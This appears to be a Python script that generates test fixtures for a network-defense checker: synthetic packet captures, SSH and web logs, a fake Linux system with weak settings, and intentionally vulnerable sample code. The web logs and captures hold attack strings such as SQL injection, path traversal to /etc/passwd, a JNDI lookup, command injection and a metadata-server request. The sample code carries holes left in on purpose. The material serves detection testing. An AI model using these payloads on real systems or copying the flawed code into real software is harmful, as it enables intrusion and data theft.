# Gera as capturas, os logs e o sistema de mentira que tools/tooltest/netdefense.sh analisa. Nada vai para a rede: so arquivos em argv[1].
import base64, os, random, struct, sys
D = sys.argv[1]; random.seed(7); T0 = 1766800000
def ip(a): return bytes(map(int, a.split('.')))
def csum(b): return 0
def ipv4(s, d, proto, p, frag=0): return struct.pack('>BBHHHBBH', 0x45, 0, 20 + len(p), 1, frag, 64, proto, 0) + ip(s) + ip(d) + p
def tcp(sp, dp, seq, ack, fl, p=b''): return struct.pack('>HHIIBBHHH', sp, dp, seq, ack, 0x50, fl, 1000, 0, 0) + p
def udp(sp, dp, p): return struct.pack('>HHHH', sp, dp, 8 + len(p), 0) + p
def eth(ty, p, s=b'\x02\0\0\0\0\1'): return b'\xff' * 6 + s + struct.pack('>H', ty) + p
F, S, R, P, A = 1, 2, 4, 8, 16
class Cap:
    def __init__(self): self.v = []
    def raw(self, t, f): self.v.append((T0 + t, f))
    def ip(self, t, s, d, proto, p): self.raw(t, eth(0x800, ipv4(s, d, proto, p)))
    def conn(self, t, s, sp, d, dp, up=b'', down=b'', cut=None, swap=False):
        self.ip(t, s, d, 6, tcp(sp, dp, 100, 0, S)); self.ip(t + .001, d, s, 6, tcp(dp, sp, 500, 101, S | A)); self.ip(t + .002, s, d, 6, tcp(sp, dp, 101, 501, A))
        parts = [(0, up)] if cut is None else [(0, up[:cut]), (cut, up[cut:])]
        if swap: parts.reverse()
        for i, (o, x) in enumerate(parts):
            if x: self.ip(t + .003 + i / 1000, s, d, 6, tcp(sp, dp, 101 + o, 501, P | A, x))
        if down: self.ip(t + .01, d, s, 6, tcp(dp, sp, 501, 101 + len(up), P | A, down))
        self.ip(t + .02, s, d, 6, tcp(sp, dp, 101 + len(up), 501 + len(down), F | A))
    def write(self, name, ng=False, be=False):
        self.v.sort(key=lambda x: x[0]); e = '>' if be else '<'
        with open(os.path.join(D, name), 'wb') as f:
            if not ng:
                f.write(struct.pack(e + 'IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
                for t, x in self.v: f.write(struct.pack(e + 'IIII', int(t), int((t % 1) * 1e6), len(x), len(x)) + x)
            else:
                f.write(struct.pack('<IIIHHqI', 0x0a0d0d0a, 28, 0x1a2b3c4d, 1, 0, -1, 28)); f.write(struct.pack('<IIHHIHHB3xHHI', 1, 32, 1, 0, 0, 9, 1, 9, 0, 0, 32))
                for t, x in self.v:
                    n = int(t * 1e9); pad = -len(x) % 4; L = 32 + len(x) + pad
                    f.write(struct.pack('<IIIIIII', 6, L, 0, n >> 32, n & 0xffffffff, len(x), len(x)) + x + b'\0' * pad + struct.pack('<I', L))
def qname(n): return b''.join(bytes([len(x)]) + x.encode() for x in n.split('.')) + b'\0'
def dns(i, n, ty=1, resp=False, rc=0, an=0): return struct.pack('>HHHHHH', i, (0x8180 if resp else 0x100) | rc, 1, an, 0, 0) + qname(n) + struct.pack('>HH', ty, 1)
def hello(host, sver=None):
    if sver: b = struct.pack('>H', sver) + b'r' * 32 + b'\0' + b'\xc0\x2f' + b'\0' + b'\0\0'; ty = 2
    else:
        h = host.encode(); x = struct.pack('>HHHBH', 0, len(h) + 5, len(h) + 3, 0, len(h)) + h; b = b'\x03\x03' + b'r' * 32 + b'\0' + b'\0\2\xc0\x2f' + b'\1\0' + struct.pack('>H', len(x)) + x; ty = 1
    m = bytes([ty]) + len(b).to_bytes(3, 'big') + b; return b'\x16\x03\x01' + struct.pack('>H', len(m)) + m
def arp(sip, mac, op=2): return eth(0x806, struct.pack('>HHBBH', 1, 0x800, 6, 4, op) + mac + ip(sip) + b'\0' * 6 + ip('192.168.0.9'), mac)
def dhcp(server):
    p = bytearray(240); p[0] = 2; p[236:240] = b'\x63\x82\x53\x63'; return udp(67, 68, bytes(p) + b'\x35\1\2\x36\4' + ip(server) + b'\xff')

c = Cap()                                                                                      # ataque.pcap
for i in range(60): c.ip(i / 50, '192.168.0.66', '192.168.0.10', 6, tcp(40000 + i, 1 + i * 7, 9, 0, S)); c.ip(i / 50 + .001, '192.168.0.10', '192.168.0.66', 6, tcp(1 + i * 7, 40000 + i, 0, 10, R | A))
for i in range(8): c.ip(5 + i, '198.51.100.9', '192.168.0.10', 6, tcp(1000 + i, 80, 1, 0, F | P | 32))
for i in range(400): c.ip(20 + i / 200, '203.0.113.%d' % (i % 200 + 1), '192.168.0.20', 6, tcp(1024 + i, 443, 5, 0, S))
c.raw(30, arp('192.168.0.1', b'\x02\0\0\0\0\xaa')); c.raw(31, arp('192.168.0.1', b'\x02\0\0\0\0\xbb'))
c.ip(32, '192.168.0.1', '255.255.255.255', 17, dhcp('192.168.0.1')); c.ip(33, '192.168.0.77', '255.255.255.255', 17, dhcp('192.168.0.77'))
for i, n in enumerate(['FILESRV', 'PRINTR', 'WPAD', 'INTRANET']): c.ip(34 + i, '192.168.0.66', '192.168.0.9', 17, udp(5355, 50000, dns(9 + i, n, 1, True, 0, 1)))
for i in range(60): c.ip(40 + i / 10, '192.168.0.31', '192.168.0.1', 17, udp(5000 + i, 53, dns(i + 1, base64.b32encode(random.randbytes(30)).decode().strip('=').lower() + '.t.tunnel-test.com', 16)))
for i in range(60): n = 'x%dqz%d.info' % (i, i * 37); c.ip(50 + i / 10, '192.168.0.1', '192.168.0.32', 17, udp(53, 6000, dns(i + 1, n, 1, True, 3)))
for i in range(15): c.conn(60 + i * 30, '192.168.0.33', 20000 + i, '198.51.100.77', 8443, b'ping')
for i in range(25): c.conn(70 + i, '198.51.100.8', 30000 + i, '192.168.0.10', 22, b'SSH-2.0-x\r\n')
for i in range(150): c.ip(80 + i / 100, '8.8.4.%d' % (i % 200), '192.168.0.20', 17, udp(53, 1234, b'\0' * 1200))
c.conn(90, '192.168.0.40', 41000, '192.168.0.10', 80, b'GET /private HTTP/1.1\r\nHost: intra.test\r\nAuthorization: Basic ' + base64.b64encode(b'maria:Segredo123') + b'\r\n\r\n')
c.conn(91, '192.168.0.40', 41001, '192.168.0.10', 21, b'USER joao\r\nPASS OutroSegredo9\r\n', b'220 ftp\r\n331\r\n')
req = b"GET /item?id=1%27%20UNION%20SELECT%20password%20FROM%20users-- HTTP/1.1\r\nHost: shop.test\r\nUser-Agent: sqlmap/1.7\r\n\r\n"
c.conn(92, '198.51.100.5', 42000, '192.168.0.10', 80, req, cut=30, swap=True)
c.conn(93, '192.168.0.41', 43000, '192.168.0.10', 443, hello('old.test'), hello(None, 0x0301))
c.conn(94, '192.168.0.42', 44000, '198.51.100.6', 4444, b'', b'uid=0(root) gid=0(root) groups=0(root)\n')
for i in range(30): c.ip(95 + i, '192.168.0.43', '198.51.100.3', 1, b'\x08\0\0\0' + random.randbytes(900))
c.write('attack.pcap'); c.write('attack-be.pcap', be=True); c.write('attack.pcapng', ng=True)

c = Cap()                                                                                      # normal.pcap: uso comum, nao pode acusar nada grave
for i in range(40): h = random.choice(['www.example.org', 'cdn.example.net', 'mail.example.com']); c.ip(i * 3.7, '192.168.0.5', '192.168.0.1', 17, udp(5000 + i, 53, dns(i + 1, h))); c.conn(i * 3.7 + random.random(), '192.168.0.5', 21000 + i, '198.51.100.%d' % (i % 9 + 1), 443, hello(h), hello(None, 0x0303))
c.raw(1, arp('192.168.0.1', b'\x02\0\0\0\0\xaa')); c.ip(2, '192.168.0.1', '192.168.0.5', 17, dhcp('192.168.0.1'))
c.write('normal.pcap')

w = lambda n, L: open(os.path.join(D, n), 'w').write('\n'.join(L) + '\n')                        # logs
L = []
for i in range(30): L.append('2026-12-20T10:%02d:00.5-03:00 srv sshd[%d]: Failed password for %sfrom 203.0.113.9 port %d ssh2' % (i, i, ('invalid user adm%d ' % i) if i % 2 else 'ana ', 4000 + i))
L.append('2026-12-20T10:31:00-03:00 srv sshd[99]: Accepted password for ana from 203.0.113.9 port 5000 ssh2')
L.append('2026-12-20T10:32:00-03:00 srv sshd[98]: Failed password for invalid user a from 1.1.1.1 port 1 from 198.51.100.44 port 555 ssh2')
L.append('2026-12-20T10:40:00-03:00 srv useradd[7]: new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/bash, from=none')
L.append('2026-12-20T10:41:00-03:00 srv sudo: pam_unix(sudo:auth): conversation failed'); L.append('2026-12-20T10:42:00-03:00 srv sudo:  bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/sh')
for i in range(20): L.append('2026-12-20T11:00:%02d-03:00 srv kernel: [1.0] [UFW BLOCK] IN=eth0 OUT= MAC=aa SRC=198.51.100.70 DST=192.168.0.10 LEN=40 PROTO=TCP SPT=5 DPT=%d WINDOW=1' % (i, 100 + i))
w('auth.log', L)
w('quiet.log', ['Dec 20 09:%02d:00 srv sshd[1]: Accepted publickey for ana from 192.168.0.5 port 1 ssh2: ED25519 SHA256:x' % i for i in range(20)] + ['Dec 20 09:30:00 srv sshd[1]: Failed password for ana from 192.168.0.5 port 1 ssh2'])
a = lambda s, m, u, st, ag='Mozilla/5.0', t='10:00:00': '%s - - [20/Dec/2026:%s -0300] "%s %s HTTP/1.1" %d 120 "-" "%s"' % (s, t, m, u, st, ag)
L = [a('192.0.2.%d' % (i % 30), 'GET', '/produto/%d?q=mesa+de+madeira&ordem=preco' % i, 200, t='10:%02d:%02d' % (i // 60, i % 60)) for i in range(300)]
L += [a('192.0.2.1', 'GET', '/busca?q=select+a+union+member', 200), a('192.0.2.1', 'GET', '/docs/como-usar-o-script', 200), a('192.0.2.2', 'GET', '/blog?title=O%27Reilly+and+sons', 200)]
w('web-normal.log', L)
L += [a('198.51.100.5', 'GET', "/item?id=1%2527%20UNION%20SELECT%20password%20FROM%20users--", 200, 'sqlmap/1.7'), a('198.51.100.5', 'GET', '/x?f=..%2f..%2f..%2fetc%2fpasswd', 404), a('198.51.100.6', 'GET', '/?a=<script>alert(1)</script>', 200), a('198.51.100.6', 'GET', '/.env', 200),
      a('198.51.100.6', 'GET', '/', 200, '${jndi:ldap://x.test/a}'), a('198.51.100.6', 'GET', '/ping?h=1;cat%20/etc/passwd', 500), a('198.51.100.6', 'GET', '/f?url=http://169.254.169.254/latest/meta-data/', 200), a('198.51.100.6', 'GET', '/reset?token=abc123SEGREDO&x=<svg/onload=1>', 403)]
L += [a('198.51.100.7', 'GET', '/old%d.zip' % i, 404) for i in range(50)] + [a('198.51.100.8', 'POST', '/login', 401) for i in range(40)]
w('web.log', L)
w('web.json', ['{"level":"info","ts":1766230000.5,"request":{"remote_ip":"198.51.100.5","method":"GET","host":"a.test","uri":"/i?id=1%27%20or%20%271%27=%271","headers":{"User-Agent":["curl/8"]}},"status":500}'])

mk = lambda p, s, m=0o644: (os.makedirs(os.path.dirname(os.path.join(D, 'sys', p)), exist_ok=True), open(os.path.join(D, 'sys', p), 'w').write(s), os.chmod(os.path.join(D, 'sys', p), m))      # sistema de mentira
hx = lambda a, p: '%08X:%04X' % (struct.unpack('<I', ip(a))[0], p)
row = lambda i, a, st, uid, ino: '   %d: %s 00000000:0000 %s 00000000:00000000 00:00000000 00000000 %5d        0 %d 1 0 100 0 0 10 0\n' % (i, a, st, uid, ino)
mk('proc/net/tcp', '  sl  local_address\n' + row(0, hx('0.0.0.0', 6379), '0A', 112, 501) + row(1, hx('127.0.0.1', 5432), '0A', 113, 502) + row(2, hx('192.168.0.10', 50000), '01', 0, 503)); mk('proc/net/udp', '  sl\n' + row(0, hx('0.0.0.0', 5353), '07', 0, 504))
mk('proc/net/tcp6', '  sl\n' + row(0, '00000000000000000000000000000000:0016', '0A', 0, 505).replace('00000000:0000 0A', '00000000000000000000000000000000:0000 0A'))
mk('proc/77/comm', 'redis-server\n'); mk('proc/77/cgroup', '0::/system.slice/redis.service\n'); os.makedirs(D + '/sys/proc/77/fd', exist_ok=True); os.symlink('socket:[501]', D + '/sys/proc/77/fd/6'); os.symlink('/tmp/redis-server', D + '/sys/proc/77/exe')
mk('etc/passwd', 'root:x:0:0:root:/root:/bin/bash\nredis:x:112:112::/:/bin/false\ntoor:x:0:0::/root:/bin/sh\nnopw::1005:1005::/home/n:/bin/sh\n'); mk('etc/shadow', 'root:$y$x:1:::::\nold:$1$ab$cd:1:::::\n', 0o644)
mk('etc/ssh/sshd_config', 'Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\nPasswordAuthentication no\nCiphers aes256-gcm@openssh.com,3des-cbc\nMatch User x\n PermitRootLogin yes\n'); mk('etc/ssh/sshd_config.d/50-cloud.conf', 'PasswordAuthentication yes\n'); mk('etc/ssh/ssh_host_rsa_key', 'x', 0o644)
mk('etc/ufw/ufw.conf', 'ENABLED=no\n'); mk('etc/default/ufw', 'DEFAULT_INPUT_POLICY="ACCEPT"\n'); mk('etc/cron.d/job', 'x', 0o666); mk('etc/sudoers', 'ana ALL=(ALL) NOPASSWD: ALL\n'); mk('etc/ld.so.preload', '/lib/x.so\n'); mk('etc/os-release', 'PRETTY_NAME="Test 1"\nSUPPORT_END=2024-01-01\n')
mk('etc/hosts', '127.0.0.1 localhost\n203.0.113.5 www.bank.test\n'); mk('etc/group', 'docker:x:999:ana\n'); mk('proc/sys/net/ipv4/tcp_syncookies', '0\n'); mk('proc/sys/kernel/randomize_va_space', '2\n'); mk('usr/bin/find', 'x', 0o755); os.chmod(D + '/sys/usr/bin/find', 0o4755)
w('open.rules', ['*filter', ':INPUT ACCEPT [0:0]', '-A INPUT -p tcp -m tcp --dport 6379 -j ACCEPT', 'COMMIT']); w('nft.rules', ['table inet filter {', ' chain input {', '  type filter hook input priority 0; policy drop;', '  ct state established,related accept', '  tcp dport 22 accept', ' }', ' chain forward {', '  type filter hook forward priority 0; policy accept;', ' }', '}'])

os.makedirs(D + '/app/.github/workflows', exist_ok=True); c2 = lambda n, s: open(os.path.join(D, 'app', n), 'w').write(s)                         # codigo com falhas
c2('bad.py', 'from flask import request\ndef a():\n    uid = request.args["id"]\n    q = "SELECT * FROM t WHERE id=" + uid\n    db.execute(q)\n    cur.execute("SELECT * FROM t WHERE id=" + uid)\n    os.system("ping " + uid)\n    requests.get(uid, verify=False)\n    return open("/data/" + request.args["f"]).read()\ndef b(uid):\n    cur.execute("SELECT 1 FROM t WHERE id=%s", (uid,))\n    x = int(request.args["n"])\n    return yaml.safe_load(s)\n')
c2('bad.js', 'app.get("/x", (req, res) => {\n  const n = req.query.n;\n  el.innerHTML = n;\n  res.redirect(req.query.next);\n  db.users.findOne(req.body);\n});\n// eval(x)\n')
c2('good.py', 'import json, subprocess\ndef f(name):\n    subprocess.run(["ls", "--", name])\n    return json.loads(open("config.json").read())\n'); c2('Dockerfile', 'FROM debian\nUSER root\nENV DB_PASSWORD=abc\n'); c2('.github/workflows/ci.yml', 'on: pull_request_target\njobs:\n  a:\n    steps:\n      - run: echo "${{ github.event.issue.title }}"\n')
c2('bad.c', 'int f(char *s) {\n    char b[10];\n    strcpy(b, s);\n    printf(s);\n    printf("%s", s);\n}\n')
